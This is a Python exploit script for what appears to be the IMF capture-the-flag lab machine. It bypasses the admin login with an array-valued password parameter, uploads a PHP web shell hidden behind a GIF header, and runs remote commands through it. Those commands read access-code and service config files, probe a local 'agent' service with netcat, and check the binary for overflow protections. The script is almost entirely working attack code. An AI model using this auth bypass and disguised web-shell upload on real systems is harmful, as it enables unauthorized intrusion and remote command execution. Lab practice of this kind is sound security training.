#!/usr/bin/env python3
"""IMF CTF - Agent service exploitation"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# Read access codes
print("=== Access codes ===")
print(cmd('cat /usr/local/bin/access_codes'))

# Read xinetd config
print("\n=== xinetd agent config ===")
print(cmd('cat /etc/xinetd.d/agent'))

# Check agent binary
print("\n=== Agent binary info ===")
print(cmd('file /usr/local/bin/agent'))
print(cmd('ls -la /usr/local/bin/agent'))

# Check if agent runs as root
print("\n=== Agent process owner ===")
print(cmd('ps aux | grep 7788'))

# Try to interact with the agent via netcat
print("\n=== Connecting to agent on port 7788 ===")
# Send input line 48093572 (from access_codes likely)
print(cmd('echo "" | nc -w 2 127.0.0.1 7788'))

# Get the access code and try it
access_code = cmd('cat /usr/local/bin/access_codes').strip()
print(f"\nAccess code value: '{access_code}'")

# Try each line as input
for line in access_code.split('\n'):
    line = line.strip()
    if line:
        result = cmd(f'echo "{line}" | nc -w 2 127.0.0.1 7788')
        print(f"Sending '{line}':")
        print(f"  Response: {result[:300]}")

# Analyze the binary for strings
print("\n=== Agent binary strings ===")
print(cmd('strings /usr/local/bin/agent | head -30'))

# Check for buffer overflow - the agent likely has a menu
# Send a longer interaction
print("\n=== Agent menu interaction ===")
# The agent probably asks for an ID, then shows a menu
result = cmd('echo -e "48093572\\n1" | nc -w 2 127.0.0.1 7788')
print(f"ID + menu 1: {result[:500]}")

result = cmd('echo -e "48093572\\n2" | nc -w 2 127.0.0.1 7788')
print(f"ID + menu 2: {result[:500]}")

result = cmd('echo -e "48093572\\n3" | nc -w 2 127.0.0.1 7788')
print(f"ID + menu 3: {result[:500]}")

# Check binary for security features
print("\n=== Binary security ===")
print(cmd('checksec --file=/usr/local/bin/agent 2>/dev/null || readelf -l /usr/local/bin/agent | grep -i stack'))
